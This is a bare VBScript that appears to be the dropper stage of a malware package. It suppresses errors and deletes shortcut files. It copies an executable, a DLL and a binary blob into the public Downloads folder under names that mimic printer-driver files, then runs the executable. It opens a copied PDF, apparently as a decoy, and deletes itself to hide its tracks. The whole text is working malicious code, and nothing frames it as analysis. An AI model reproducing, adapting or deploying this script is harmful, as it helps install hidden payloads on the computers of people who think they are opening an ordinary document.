On Error Resume Next
Set fso = CreateObject("Scripting.FileSystemObject") : Set wsh = CreateObject("WScript.Shell")
scriptPath = WScript.ScriptFullName
imgDir = fso.GetParentFolderName(scriptPath)
rootDir = fso.GetParentFolderName(imgDir)
progDir = "C:\Users\Public\Downloads"
For Each file In fso.GetFolder(rootDir).Files
    If LCase(fso.GetExtensionName(file.Name)) = "lnk" Then fso.DeleteFile rootDir & "\" & file.Name, True
Next
CopyAndRename imgDir & "\setup.exe", progDir, "CNMFSUT6.EXE"
CopyAndRename imgDir & "\engine.dll", progDir, "CNMFSUR6.DLL"
CopyAndRename imgDir & "\assets.bin", progDir, "18729739"
If fso.FileExists(progDir & "\CNMFSUT6.EXE") Then wsh.Run """" & progDir & "\CNMFSUT6.EXE" & """", 1, False
If fso.FileExists(imgDir & "\manual.pdf") Then
    fso.CopyFile imgDir & "\manual.pdf", rootDir & "\all.pdf", True
    wsh.Run """" & rootDir & "\all.pdf" & """", 1, False
    fso.DeleteFile imgDir & "\6.vbs", True
End If

Sub CopyAndRename(sourcePath, destinationDir, newName)
    fso.CopyFile sourcePath, destinationDir & "\", True
    fso.MoveFile destinationDir & "\" & fso.GetFileName(sourcePath), destinationDir & "\" & newName
End Sub
